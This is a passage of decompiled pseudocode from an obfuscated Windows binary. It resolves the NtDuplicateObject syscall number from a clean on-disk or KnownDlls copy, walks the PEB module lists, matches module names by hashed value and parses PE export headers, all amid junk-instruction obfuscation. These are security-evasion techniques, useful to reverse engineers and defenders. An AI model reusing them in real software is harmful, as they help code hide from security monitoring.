      *((_QWORD *)&v461 + 1) += 8i64;
    }
    if ( *(_QWORD *)&v497[0] )
      (***(void (__fastcall ****)(_QWORD, __int64))&v497[0])(*(_QWORD *)&v497[0], 1i64);
    v123 = v461;
    v124 = v462;
    v462 = 0i64;
    v461 = 0i64;
    *(_OWORD *)((char *)v497 + 8) = v123;
    *(_OWORD *)((char *)&v497[1] + 8) = v124;
    *(_QWORD *)&v497[0] = &unk_7FF61F993858;
    BYTE8(v497[2]) = 0;
    sub_7FF61F387EE0(&v460);
    goto LABEL_311;
  }
  LOBYTE(v479[1]) = BYTE4(v460);
  v479[0] = v460;
  v480 = v461;
  v461 = 0i64;
  sub_7FF61F387EE0(&v460);
  _R13D = BYTE4(g_SSN_NtDuplicateObject);
  if ( BYTE4(g_SSN_NtDuplicateObject) == 1 )
  {
    LODWORD(_RDI) = g_SSN_NtDuplicateObject;
    _BL = _R12 + 99;
    __asm { rcl     bl, 33h }
    v52 = 1233210801 * *(_DWORD *)off_7FF61FA4CEB0(0xC15CCBD017FC71CCui64, 0x6EB10D3A4C47D127i64, v497) % 0x1Fu;
    v53 = -20484810 << v52;
    DWORD2(_RDI) = 0xFF63B69B >> ~v52;
    v54 = (_DWORD *)off_7FF61FA4CE60(0x49F8943F9F264BA0i64, 0xFFD30B7614BEB4C9ui64, v497);
    *((_QWORD *)&_RDI + 1) = (unsigned int)v53 | DWORD2(_RDI);
    _R8 = _RDI + v55;
    _RCX = (unsigned __int64)(138547333i64 * *((_QWORD *)&_RDI + 1)) >> 32;
    __asm { rcl     r8b, cl }
    LOWORD(_R10) = __ROL2__(v59, 10);
    __asm { rcl     dx, cl }
    v63 = DWORD2(_RDI) % 0x1F;
    __asm { rcr     r10w, 0B3h }
    v64 = (DWORD2(_RDI) % 0x1F) ^ 0x1F;
    _BitScanReverse64(&_R10, _R12);
    LOWORD(_R10) = _R15 - 14186 + _R10;
    LOBYTE(_R10) = (0x17C345CDu >> (DWORD2(_RDI) % 0x1F)) | _R10;
    LOWORD(_R10) = (__int16)_R10 >> ((DWORD2(_RDI) % 0x1F) ^ 0x1F);
    LOBYTE(_R10) = 1;
    __asm { rcl     r10w, 99h }
    v65 = (_RDI ^ ((0x17C345CDu >> v63) | (797346715 << (v63 ^ 0x1F))))
        - ((2111489498 << v63) | (0x3EED62EDu >> (v63 ^ 0x1F)));
    v66 = ((unsigned int)(445198071 * *v54) >> (v63 + 1)) | ((445198071 * *v54) << (v63 ^ 0x1F));
    v67 = v66 % 0xA - 7;
    if ( v66 % 0xA < 7 )
      v67 = v66 % 0xA + 3;
    *(_QWORD *)&_RDI = &unk_7FF61FA4CAD8;
    v68 = (*((__int64 (__fastcall **)(_QWORD, _QWORD, _OWORD *))&unk_7FF61FA4CAD8 + v67 + 101))(v65, v66, v497);
    v69 = (_DWORD *)off_7FF61FA4CE78(0x73DF89CFEFD60DDCi64, 0xD9511D0AA379490Bui64, v497);
    v70 = (unsigned __int8)v63;
    LOBYTE(v70) = (unsigned __int8)v457 | v63;
    _R8 = (__int64)v70 >> ((138547333 * (unsigned __int64)v66) >> 32);
    _ECX = 32 * (v66 / 0x1F);
    LOWORD(_R8) = ~v72;
    __asm
    {
      rcl     r8, 0A3h
      rcr     r8b, cl
    }
    LOBYTE(_ECX) = ~(v66 % 0x1F);
    _DX = 0;
    v75 = (v68 >> (v66 % 0x1F + 1)) | (v68 << _ECX);
    __asm { rcr     dx, cl }
    v77 = DWORD2(_RDI) ^ (1861206045 * *v69);
    LOBYTE(_R8) = 0;
    LOBYTE(_ECX) = BYTE8(_RDI) ^ (29 * *(_BYTE *)v69);
    __asm { rcr     r8b, cl }
    v78 = v77 % 0xA - 7;
    if ( v77 % 0xA < 7 )
      v78 = v77 % 0xA + 3;
    v79 = v77 ^ (*((__int64 (__fastcall **)(_QWORD, _QWORD, __int64 *))&unk_7FF61FA4CAD8 + v78 + 101))(v75, v77, &v460);
    _R12 = (1161068838 << v63) | (0x229A4093u >> v64);
    v80 = ((1161068838 << v63) | (0x229A4093u >> v64)) % 0xA;
    v81 = v80 - 7;
    if ( v80 < 7 )
      v81 = v80 + 3;
    DWORD2(_RDI) = (*((__int64 (__fastcall **)(_QWORD, _QWORD, _OWORD *))&unk_7FF61FA4CAD8 + v81 + 101))(
                     v79,
                     (unsigned int)_R12,
                     v497)
                 - _R12;
    if ( !DWORD2(_RDI) )
      goto LABEL_69;
LABEL_74:
    if ( (_R13D & 1) == 0 )
    {
      v84 = 1233210801 * *(_DWORD *)off_7FF61FA4CEB0(0xC15CCBD017FC71CCui64, 0x6EB10D3A4C47D127i64, v497);
      if ( !v87 )
        BYTE1(v85) = BYTE1(_RDI);
      __asm { rcl     r13d, 0AEh }
      LOBYTE(_RDI) = (_BYTE)_RDI << v84;
      v89 = v84;
      LOBYTE(v85) = v86;
      v90 = v84 % 0x1F;
      v91 = -20484810 << v90;
      v92 = ~v90;
      v93 = v91 | (0xFF63B69B >> v92);
      __rdtsc();
      LOWORD(v85) = __ROR2__(v85, v92);
      _R9 = v85 >> 6;
      v95 = v93 - ((unsigned __int64)(138547333 * v93) >> 32) + __ROR1__(v89 > (unsigned __int16)v457, v92);
      _DI = (__int16)((unsigned __int16)_RDI >> v92) >> v92;
      __asm { rcr     r9b, 29h }
      v97 = (unsigned int)v93 % 0x1F;
      _CL = (unsigned int)v93 % 0x1F;
      HIBYTE(_DI) ^= (unsigned __int16)((unsigned int)v93 % 0x1F) >> 8;
      LOBYTE(_DI) = v95;
      v99 = _CL ^ 0x1F;
      __asm { rcr     di, cl }
      v102 = 101i64;
      if ( ((1161068838 << v97) | (0x229A4093u >> (v97 ^ 0x1F))) % 0xA != 9 )
        v102 = ((1161068838 << v97) | (0x229A4093u >> (v97 ^ 0x1F))) % 0xA + 102;
      *(_QWORD *)&_RDI = qword_7FF61FA4C638;
      v101 = (1161068838 << v97) | (0x229A4093u >> (v97 ^ 0x1F));
      v103 = ((__int64 (__fastcall **)(_QWORD, __int64, __int64 *))qword_7FF61FA4C638)[v102](
               (unsigned int)(v101 + DWORD2(_RDI)),
               v101,
               &v460);
      v104 = (_DWORD *)off_7FF61FA4CE78(0x73DF89CFEFD60DDCi64, 0xD9511D0AA379490Bui64, v497);
      v105 = (unsigned int)v93 ^ (1861206045 * *v104);
      v106 = v105 ^ v103;
      v107 = ((unsigned int)v93 ^ (1861206045 * *v104)) % 0xA;
      v108 = 101i64;
      if ( v107 != 9 )
        v108 = v107 + 102;
      v109 = ((__int64 (__fastcall **)(_QWORD, __int64, _OWORD *))qword_7FF61FA4C638)[v108](v106, v105, v497);
      *(_QWORD *)&_RAX = off_7FF61FA4CE60(0x49F8943F9F264BA0i64, 0xFFD30B7614BEB4C9ui64, v497);
      LOBYTE(v111) = (int)_RAX >> 31;
      _RAX = (__int64)_RAX;
      _CL = (unsigned int)v93 % 0x1F + 1;
      __asm { rcl     dh, cl }
      _R9 = v111 & ~(1i64 << v113);
      v115 = ((unsigned int)(445198071 * *(_DWORD *)_RAX) >> _CL) | ((445198071 * *(_DWORD *)_RAX) << v99);
      __asm { rcr     r9, 24h }
      _R9 = (unsigned __int16)(v116 + 7826);
      __asm { rcr     r9, 23h }
      _ECX = 32 * ((unsigned int)v115 / 0x1F);
      __asm { rcl     r9d, cl }
      _ECX = (unsigned int)v115 % 0x1F + 1;
      v120 = v109 << _ECX;
      LOBYTE(_ECX) = v121 + _ECX;
      LOWORD(_R9) = (char)v97;
      __asm { rcr     ecx, 0B4h }
      LODWORD(_R9) = -(int)_R9;
      LOBYTE(_R9) = v97 ^ _R9;
      _R12 = v120 | (v109 >> ~((unsigned int)v115 % 0x1F));
      LOWORD(_R9) = v93 & _R9;
      __asm { rcr     r9w, 0B6h }
      v122 = 101i64;
      if ( (unsigned int)v115 % 0xA != 9 )
        v122 = (unsigned int)v115 % 0xA + 102;
      g_SSN_NtDuplicateObject = (((2111489498 << v97) | (0x3EED62EDu >> v99))
                               + (unsigned int)((__int64 (__fastcall **)(_QWORD, __int64, _OWORD *))qword_7FF61FA4C638)[v122](
                                                 (unsigned int)_R12,
                                                 v115,
                                                 v497)) ^ ((0x17C345CDu >> v97) | (797346715 << v99)) | 0x100000000i64;
    }
LABEL_275:
    v82 = 0i64;
    goto LABEL_276;
  }
  DWORD2(_RDI) = Exens_ResolveSSN_FromCleanDiskOrKnownDlls(793603210, -619745537);
  if ( DWORD2(_RDI) )
    goto LABEL_74;
LABEL_69:
  if ( qword_7FF61FA5C690 )
  {
    v82 = qword_7FF61FA5C690 ^ 0x57B13D1AE8C91977i64;
    DWORD2(_RDI) = 0;
    goto LABEL_276;
  }
  Ldr = NtCurrentPeb()->Ldr;
  *((_QWORD *)&_RDI + 1) = &Ldr->InMemoryOrderModuleList;
  *(_QWORD *)&_RDI = Ldr->InMemoryOrderModuleList.Flink;
  sub_7FF61F871010(v507, _RDI - 16, 152i64);
  _RBX = (__int64)&Ldr->InLoadOrderModuleList;
  sub_7FF61F871010(&v519, _RBX, 152i64);
  *((_QWORD *)&v497[0] + 1) = _RDI;
  sub_7FF61F871010(&v497[1], v507, 152i64);
  v499 = 1;
  v500 = *((_QWORD *)&_RDI + 1);
  sub_7FF61F871010(v501, &v519, 152i64);
  v502 = 1;
  v503[0] = 0;
  ((void (__fastcall *)(_QWORD, _DWORD *, _QWORD))loc_7FF62032F0D5)(0i64, v503, 0i64);
  sub_7FF61F871010(&v460, v497, 352i64);
  __asm { rcr     sil, 0ACh }
  v478 = v503[0];
  v482 = v460;
  v554 = *((_QWORD *)&v461 + 1);
  v128 = v461;
  v560 = *((_QWORD *)&v462 + 1);
  v555 = v462;
  v497[0] = v463;
  v497[1] = v464;
  v497[2] = v465;
  v498 = v466;
  v129 = v467;
  v564 = v468;
  v565 = v469;
  v562 = v470;
  *(_OWORD *)&v507[32] = v473;
  *(_OWORD *)&v507[16] = v472;
  *(_OWORD *)v507 = v471;
  *(_QWORD *)&_RDI = v474;
  LOWORD(_RCX) = *(_WORD *)((char *)v475 + 3);
  *(_DWORD *)((char *)v567 + 3) = *(_DWORD *)((char *)v475 + 3);
  v567[0] = v475[0];
  _R12 = v476;
  _BitScanForward64((_QWORD *)&_RDI + 1, (unsigned __int16)_R8);
  LOWORD(_R13) = v477;
  _AL = (BYTE8(_RDI) ^ (1 << (char)v457)) & 0xAB;
  __asm { rcr     al, cl }
  v570 = v477;
LABEL_89:
  v569 = _R13 & (v128 != _R12);
  v511 = v129;
  v561 = v129 >> 1;
  v518 = v129 & 0xFFFE;
  while ( 1 )
  {
    LOBYTE(v568) = _RDI;
    if ( (_RDI & 1) != 0 )
    {
      if ( v128 == _R12 )
        goto LABEL_216;
      v510 = 0;
      v521 = 0;
      if ( v129 < 2u )
      {
        v134 = 7i64;
        v135 = 0i64;
        v136 = 0i64;
        v137 = 0i64;
        goto LABEL_100;
      }
      v556 = 0i64;
      *(_QWORD *)&v557 = 0i64;
      *((_QWORD *)&v557 + 1) = 7i64;
      *(_QWORD *)&_RDI = &v556;
      if ( v129 <= 0xFu )
      {
        _RBX = v561;
        *(_QWORD *)&v557 = v561;
        __asm
        {
          rcl     r8w, cl
          rcl     ch, 0B8h
        }
        sub_7FF61F8716B0(&v556, 0i64);
        *((_WORD *)&v556 + _RBX) = 0;
        if ( *((_QWORD *)&v557 + 1) < 8ui64 )
          goto LABEL_99;
      }
      else
      {
        sub_7FF61F220190((unsigned int)&v556, v561, (_DWORD)_R8, v561, 0);
        if ( *((_QWORD *)&v557 + 1) < 8ui64 )
        {
LABEL_99:
          sub_7FF61F871010(_RDI, v562, v511);
          v136 = *((_QWORD *)&v556 + 1);
          v137 = (void *)v556;
          v134 = *((_QWORD *)&v557 + 1);
          v135 = v557;
LABEL_100:
          v549 = v137;
          v550 = v136;
          v551 = v135;
          v552 = v134;
          v553 = 1;
          sub_7FF61F24DE70(&v519, &v549);
          if ( v553 == 1 && v552 >= 8 )
          {
            v142 = v549;
            if ( 2 * v552 + 2 >= 0x1000 )
            {
              if ( (unsigned __int64)v549 - *((_QWORD *)v549 - 1) - 8 >= 0x20 )
                sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
              v142 = (void *)*((_QWORD *)v549 - 1);
            }
            sub_7FF61F55F4AC(v142);
          }
          v140 = *((_QWORD *)&v519 + 1);
          v141 = v519;
          v138 = *((_QWORD *)&v520 + 1);
          v139 = v520;
          goto LABEL_107;
        }
      }
      *(_QWORD *)&_RDI = v556;
      goto LABEL_99;
    }
    if ( !v569 )
    {
LABEL_216:
      LOBYTE(_RDI) = 1;
      goto LABEL_218;
    }
    v510 = 0;
    v138 = 7i64;
    v139 = 0i64;
    v140 = 0i64;
    v141 = 0i64;
LABEL_107:
    v542 = v141;
    v543 = v140;
    v544 = v139;
    v545 = v138;
    v546 = 1;
    sub_7FF61F24DE70(&v508, &v542);
    if ( v546 == 1 && v545 >= 8 )
    {
      v144 = v542;
      if ( 2 * v545 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)(v542 - 8 - *(_QWORD *)(v542 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v144 = *(_QWORD *)(v542 - 8);
      }
      sub_7FF61F55F4AC(v144);
    }
    __asm { rcl     dil, cl }
    v526 = v509;
    v525 = v508;
    v146 = &v525;
    if ( *((_QWORD *)&v509 + 1) >= 8ui64 )
      v146 = (__int128 *)v525;
    if ( (_QWORD)v509 )
    {
      _RBX = (__int64)v146 + 2 * v509;
      v147 = v146;
      do
      {
        *(_WORD *)v147 = sub_7FF61F842EE4(*(unsigned __int16 *)v146);
        v146 = (__int128 *)((char *)v146 + 2);
        v147 = (__int128 *)((char *)v147 + 2);
      }
      while ( v146 != (__int128 *)_RBX );
      _CL = v526;
      LOWORD(_R13) = v570;
      if ( (_QWORD)v526 )
      {
        v148 = *((_QWORD *)&v526 + 1);
        v149 = &v525;
        if ( *((_QWORD *)&v526 + 1) >= 8ui64 )
        {
          v149 = (__int128 *)v525;
          __asm { rcr     r8b, 87h }
        }
        LODWORD(_R8) = -1;
        _R10 = 0;
        __asm { rcr     r10b, cl }
        v153 = 0i64;
        do
        {
          v154 = *((unsigned __int16 *)v149 + v153);
          _R8D = dword_7FF61F992E40[(unsigned __int8)(v154 ^ (unsigned __int8)_R8)] ^ ((unsigned int)_R8 >> 8) ^ 0xFEA1C0DE;
          v156 = (v154 >> 8) ^ (unsigned __int8)_R8D;
          v157 = _R8D >> 8;
          LOBYTE(_R8D) = (unsigned __int8)v457;
          __asm { rcr     r8b, 90h }
          v158 = dword_7FF61F992E40[v156] ^ v157;
          LODWORD(_R8) = v158 ^ 0xFEA1C0DE;
          ++v153;
        }
        while ( (_QWORD)v526 != v153 );
        if ( v158 == 656884054 )
        {
          v492 = v498;
          v491 = v497[2];
          v490 = v497[1];
          v489 = v497[0];
          v547 = v564;
          v548 = v565;
          v486 = *(_OWORD *)v507;
          v487 = *(_OWORD *)&v507[16];
          v488 = *(_OWORD *)&v507[32];
          _DX = *(_WORD *)((char *)v567 + 3);
          *(_DWORD *)((char *)v563 + 3) = *(_DWORD *)((char *)v567 + 3);
          v563[0] = v567[0];
          LODWORD(_RBX) = 1;
          v513 = v560;
          v514 = v555;
          v516 = v554;
          v517 = v128;
          LOWORD(v515) = v129;
          LOWORD(_RCX) = v562;
          v512 = v562;
          goto LABEL_191;
        }
      }
    }
    v558 = 0;
    v510 = 0;
    if ( (v568 & 1) == 0 )
    {
      v166 = 7i64;
      v167 = 0i64;
      v168 = 0i64;
      v169 = 0i64;
      goto LABEL_140;
    }
    v521 = 0;
    __asm { rcr     bh, cl }
    v161 = &v522;
    if ( v129 < 2u )
    {
      v162 = 7i64;
      v163 = 0i64;
      v164 = 0i64;
      v165 = 0i64;
      goto LABEL_133;
    }
    v522 = 0i64;
    v523 = 0i64;
    v524 = 7i64;
    if ( v129 <= 0xFu )
    {
      _R13 = v561;
      v523 = v561;
      sub_7FF61F8716B0(&v522, 0i64);
      *((_WORD *)&v522 + _R13) = 0;
      if ( v524 < 8 )
        goto LABEL_132;
LABEL_131:
      v161 = (__int128 *)v522;
      goto LABEL_132;
    }
    sub_7FF61F220190((unsigned int)&v522, v561, (_DWORD)_R8, v561, 0);
    if ( v524 >= 8 )
      goto LABEL_131;
LABEL_132:
    sub_7FF61F871010(v161, v562, v511);
    v164 = *((_QWORD *)&v522 + 1);
    v165 = (void *)v522;
    v163 = v523;
    v162 = v524;
LABEL_133:
    v549 = v165;
    v550 = v164;
    v551 = v163;
    v552 = v162;
    v553 = 1;
    sub_7FF61F24DE70(&v519, &v549);
    if ( v553 == 1 && v552 >= 8 )
    {
      v170 = v549;
      if ( 2 * v552 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)v549 - *((_QWORD *)v549 - 1) - 8 >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v170 = (void *)*((_QWORD *)v549 - 1);
      }
      sub_7FF61F55F4AC(v170);
    }
    v168 = *((_QWORD *)&v519 + 1);
    v169 = v519;
    v166 = *((_QWORD *)&v520 + 1);
    v167 = v520;
LABEL_140:
    v542 = v169;
    v543 = v168;
    v544 = v167;
    v545 = v166;
    v546 = 1;
    v171 = sub_7FF61F24DE70(&v508, &v542);
    if ( v546 == 1 )
    {
      v171 = v545;
      if ( v545 >= 8 )
      {
        v174 = v542;
        if ( 2 * v545 + 2 >= 0x1000 )
        {
          if ( (unsigned __int64)(v542 - 8 - *(_QWORD *)(v542 - 8)) >= 0x20 )
            goto LABEL_566;
          v174 = *(_QWORD *)(v542 - 8);
        }
        v171 = sub_7FF61F55F4AC(v174);
      }
    }
    _RAX = __ROR8__(v171 ^ 4, _CL);
    _BitScanForward((unsigned __int16 *)&_RAX, _R13);
    LOWORD(_RAX) = _RAX & 0xA03B;
    LOBYTE(_RAX) = __ROL4__(_RAX, _CL);
    __asm { rcl     al, cl }
    v520 = v509;
    v519 = v508;
    if ( !(_QWORD)v509 )
      goto LABEL_150;
    v176 = &v519;
    if ( *((_QWORD *)&v520 + 1) >= 8ui64 )
      v176 = (__int128 *)v519;
    v177 = (char *)v176 + 2 * v509;
    LOWORD(v173) = 46;
    v178 = sub_7FF61F579240(v176, v177, v173);
    v12 = v178 == (_QWORD)v177;
    v180 = v178 - (_QWORD)v176;
    if ( v180 != -2 && !v12 )
    {
      v454 = &v549;
      _RCX = &v505;
      __asm { rcr     r9, cl }
      sub_7FF61F24E070(&v505, &v519, 0i64, v180 >> 1);
      if ( *((_QWORD *)&v520 + 1) >= 8ui64 )
      {
        v195 = v519;
        if ( (unsigned __int64)(2i64 * *((_QWORD *)&v520 + 1) + 2) >= 0x1000 )
        {
          if ( (unsigned __int64)(v519 - 8 - *(_QWORD *)(v519 - 8)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v195 = *(_QWORD *)(v519 - 8);
        }
        sub_7FF61F55F4AC(v195);
      }
    }
    else
    {
LABEL_150:
      v506 = v520;
      v505 = v519;
    }
    v483 = v505;
    v484 = v506;
    *(_QWORD *)&v506 = 0i64;
    *((_QWORD *)&v506 + 1) = 7i64;
    LOWORD(v505) = 0;
    v485 = 1;
    sub_7FF61F24DE70(&v556, &v483);
    if ( v485 == 1 )
    {
      if ( *((_QWORD *)&v484 + 1) >= 8ui64 )
      {
        v181 = v483;
        if ( (unsigned __int64)(2i64 * *((_QWORD *)&v484 + 1) + 2) >= 0x1000 )
        {
          if ( (unsigned __int64)(v483 - 8 - *(_QWORD *)(v483 - 8)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v181 = *(_QWORD *)(v483 - 8);
        }
        sub_7FF61F55F4AC(v181);
      }
      *(_QWORD *)&v484 = 0i64;
      *((_QWORD *)&v484 + 1) = 7i64;
      LOWORD(v483) = 0;
    }
    if ( *((_QWORD *)&v506 + 1) >= 8ui64 )
    {
      v182 = v505;
      if ( (unsigned __int64)(2i64 * *((_QWORD *)&v506 + 1) + 2) >= 0x1000 )
      {
        if ( (unsigned __int64)(v505 - 8 - *(_QWORD *)(v505 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v182 = *(_QWORD *)(v505 - 8);
      }
      sub_7FF61F55F4AC(v182);
    }
    v520 = v557;
    v519 = v556;
    v183 = *((_QWORD *)&v557 + 1);
    _RCX = v556;
    v184 = &v519;
    if ( *((_QWORD *)&v557 + 1) >= 8ui64 )
      v184 = (__int128 *)v519;
    if ( !(_QWORD)v557 )
    {
      LODWORD(_RBX) = 0;
      LOWORD(_R13) = v570;
      if ( *((_QWORD *)&v557 + 1) > 7ui64 )
        goto LABEL_186;
      goto LABEL_190;
    }
    v185 = 2 * v557;
    v186 = 0i64;
    do
    {
      *(_WORD *)((char *)v184 + v186) = sub_7FF61F842EE4(*(unsigned __int16 *)((char *)v184 + v186));
      v186 += 2i64;
    }
    while ( v185 != v186 );
    _RCX = v519;
    LOWORD(v186) = __ROL2__(v186, 56);
    _DX = v520;
    v187 = (unsigned int)v186 >> v519;
    v183 = *((_QWORD *)&v520 + 1);
    LODWORD(v187) = v187 | (1 << v187);
    _R13 = v187 << v519;
    __asm { rcr     r13b, cl }
    LOWORD(_R13) = v570;
    if ( !(_QWORD)v520 )
    {
      LODWORD(_RBX) = 0;
LABEL_183:
      if ( *((_QWORD *)&v520 + 1) > 7ui64 )
        goto LABEL_186;
      goto LABEL_190;
    }
    _R8 = &v519;
    if ( *((_QWORD *)&v520 + 1) >= 8ui64 )
      _R8 = (__int128 *)v519;
    v188 = -1;
    v189 = 0i64;
    do
    {
      v190 = *((unsigned __int16 *)_R8 + v189);
      v191 = dword_7FF61F992E40[(unsigned __int8)(v190 ^ v188)] ^ (v188 >> 8) ^ 0xFEA1C0DE;
      v192 = dword_7FF61F992E40[(v190 >> 8) ^ (unsigned __int8)v191] ^ (v191 >> 8);
      v188 = v192 ^ 0xFEA1C0DE;
      ++v189;
    }
    while ( (_QWORD)v520 != v189 );
    if ( v192 == 656884054 )
    {
      v492 = v498;
      v491 = v497[2];
      v490 = v497[1];
      v489 = v497[0];
      v547 = v564;
      v548 = v565;
      v486 = *(_OWORD *)v507;
      v183 = *((_QWORD *)&v520 + 1);
      v487 = *(_OWORD *)&v507[16];
      v488 = *(_OWORD *)&v507[32];
      LODWORD(_R8) = *(_DWORD *)((char *)v567 + 3);
      *(_DWORD *)((char *)v563 + 3) = *(_DWORD *)((char *)v567 + 3);
      v563[0] = v567[0];
      LODWORD(_RBX) = 1;
      v512 = v562;
      LOWORD(v515) = v129;
      v517 = v128;
      v516 = v554;
      v514 = v555;
      _DX = v560;
      v513 = v560;
      goto LABEL_183;
    }
    LODWORD(_RBX) = 0;
    if ( *((_QWORD *)&v520 + 1) >= 8ui64 )
    {
LABEL_186:
      if ( (unsigned __int64)(2 * v183 + 2) >= 0x1000 )
      {
        if ( (unsigned __int64)(_RCX - 8 - *(_QWORD *)(_RCX - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        _RCX = *(_QWORD *)(_RCX - 8);
      }
      sub_7FF61F55F4AC(_RCX);
    }
LABEL_190:
    v148 = *((_QWORD *)&v526 + 1);
LABEL_191:
    *(_QWORD *)&_RDI = (unsigned __int8)v568;
    if ( v148 >= 8 )
    {
      v196 = v525;
      if ( 2 * v148 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)(v525 - 8 - *(_QWORD *)(v525 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v196 = *(_QWORD *)(v525 - 8);
      }
      sub_7FF61F55F4AC(v196);
    }
    if ( (_DWORD)_RBX )
      break;
    if ( (_RDI & 1) != 0 )
    {
      v128 = v560;
      v554 = *(_QWORD *)(v560 - 16);
      v555 = *(_QWORD *)(v560 - 8);
      v199 = *(_QWORD *)v560;
      v498 = *(_OWORD *)(v560 + 56);
      v497[2] = *(_OWORD *)(v560 + 40);
      v497[1] = *(_OWORD *)(v560 + 24);
      v497[0] = *(_OWORD *)(v560 + 8);
      v129 = *(_WORD *)(v560 + 72);
      v565 = *(_WORD *)(v560 + 78);
      v564 = *(_DWORD *)(v560 + 74);
      _RCX = *(_QWORD *)(v560 + 80);
      v562 = _RCX;
      *(_OWORD *)&v507[16] = *(_OWORD *)(v560 + 104);
      *(_OWORD *)&v507[32] = *(_OWORD *)(v560 + 120);
      *(_OWORD *)v507 = *(_OWORD *)(v560 + 88);
      v560 = v199;
      goto LABEL_89;
    }
  }
  *(_QWORD *)&_RDI = 0i64;
  __asm { rcr     dx, cl }
LABEL_218:
  if ( v478 )
    sub_7FF620316550(0i64);
  if ( (_BYTE)_RDI )
  {
    v206 = sub_7FF61F55F470(32i64);
    *(_BYTE *)(v206 + 8) = 32;
    *(_DWORD *)(v206 + 16) = 1780122670;
    *(_WORD *)(v206 + 20) = 280;
    *(_QWORD *)v206 = &unk_7FF61F98AEE0;
    v507[8] = 32;
    *(_QWORD *)v507 = &unk_7FF61F98AEF0;
    v507[16] = 0;
    *(_QWORD *)&v507[24] = v206;
    sub_7FF61F24DD60(&v460, v507);
    v207 = v462;
    v462 = 0i64;
    v208 = v461;
    v461 = 0i64;
    *(_QWORD *)&_RDI = &unk_7FF61F98AF00;
    *(_QWORD *)&v497[0] = &unk_7FF61F98AF00;
    *(_OWORD *)((char *)v497 + 8) = 0i64;
    *(_OWORD *)((char *)&v497[1] + 8) = 0i64;
    sub_7FF61F289F10(v497);
    sub_7FF61F21FAE0(&v460);
    *(_QWORD *)v507 = &unk_7FF61F98AEF0;
    if ( *(_QWORD *)&v507[24] )
      (***(void (__fastcall ****)(_QWORD, __int64))&v507[24])(*(_QWORD *)&v507[24], 1i64);
    v541 = 0;
    *(_OWORD *)&v527[8] = v208;
    *(_OWORD *)&v527[24] = v207;
    *(_QWORD *)v527 = &unk_7FF61F98AF00;
    v209 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v209 + 8) = 1;
    *(_DWORD *)(v209 + 16) = 1273154644;
    *(_WORD *)(v209 + 20) = 21;
    *(_QWORD *)v209 = &unk_7FF61F98AA70;
    *(_QWORD *)&v497[0] = v209;
    sub_7FF61F28A0E0(&v527[8], v497);
    if ( *(_QWORD *)&v497[0] )
      (***(void (__fastcall ****)(_QWORD, __int64))&v497[0])(*(_QWORD *)&v497[0], 1i64);
    v210 = *(_QWORD *)&v527[24];
    v211 = *(_QWORD *)&v527[8];
    *((_QWORD *)&_RDI + 1) = *(_QWORD *)&v527[16];
    memset(&v527[8], 0, 32);
    *(_QWORD *)&v497[0] = &unk_7FF61F98AF00;
    *(_OWORD *)((char *)v497 + 8) = 0i64;
    *(_OWORD *)((char *)&v497[1] + 8) = 0i64;
    sub_7FF61F289F10(v497);
    if ( (v541 & 1) == 0 )
    {
      *(_QWORD *)v527 = &unk_7FF61F98AA68;
      v212 = *(_QWORD **)&v527[8];
      if ( *(_QWORD *)&v527[8] )
      {
        *(_QWORD *)&_RDI = *(_QWORD *)&v527[16];
        if ( *(_QWORD *)&v527[8] != *(_QWORD *)&v527[16] )
        {
          do
          {
            if ( *v212 )
              (**(void (__fastcall ***)(_QWORD, __int64))*v212)(*v212, 1i64);
            ++v212;
          }
          while ( v212 != (_QWORD *)_RDI );
          v212 = *(_QWORD **)&v527[8];
        }
        if ( *(_QWORD *)&v527[24] - (_QWORD)v212 >= 0x1000ui64 )
        {
          if ( (unsigned __int64)v212 - *(v212 - 1) - 8 >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v212 = (_QWORD *)*(v212 - 1);
        }
        sub_7FF61F55F4AC(v212);
      }
    }
    goto LABEL_264;
  }
  v541 = 1;
  *(_QWORD *)v527 = v482;
  *(_QWORD *)&v527[8] = v517;
  *(_QWORD *)&v527[16] = v516;
  *(_QWORD *)&v527[24] = v514;
  *(_QWORD *)&v527[32] = v513;
  v528 = v489;
  v529 = v490;
  v530 = v491;
  v531 = v492;
  v532 = v515;
  v533 = v547;
  v534 = v548;
  v535 = v512;
  v536 = v486;
  v537 = v487;
  v538 = v488;
  v539 = v568;
  *(_DWORD *)v540 = v563[0];
  *(_DWORD *)&v540[3] = *(_DWORD *)((char *)v563 + 3);
  sub_7FF61F871010(v456, v527, 176i64);
  if ( v458 != 1
    || (v214 = v457[0]) == 0
    || *(_WORD *)v457[0] != 23117
    || (v215 = *(int *)(v457[0] + 60i64), *(_DWORD *)(v457[0] + v215) != 17744)
    || (v216 = v457[0] + v215, v217 = *(unsigned __int16 *)(v216 + 24), v217 != 267) && v217 != 523 )
  {
    v222 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v222 + 8) = 1;
    *(_DWORD *)(v222 + 16) = 1780122670;
    *(_WORD *)(v222 + 20) = 49;
    *(_QWORD *)v222 = &unk_7FF61F98AA70;
    BYTE8(v519) = 32;
    *(_QWORD *)&v519 = &unk_7FF61F98AEF0;
    LOBYTE(v520) = 1;
    *((_QWORD *)&v520 + 1) = v222;
    sub_7FF61F24DD60(v507, &v519);
    goto LABEL_242;
  }
  LOWORD(_RDI) = v213;
  __asm { rcr     rdi, 90h }
  v219 = 16 * (unsigned int)((unsigned __int16)v217 != 267);
  *(_QWORD *)&_RDI = *(unsigned int *)(v219 + v216 + 120);
  if ( !*(_DWORD *)(v219 + v216 + 120)
    || (v220 = *(unsigned int *)(v457[0] + _RDI + 24), !*(_DWORD *)(v457[0] + _RDI + 24)) )
  {
LABEL_536:
    v435 = sub_7FF61F55F470(32i64);
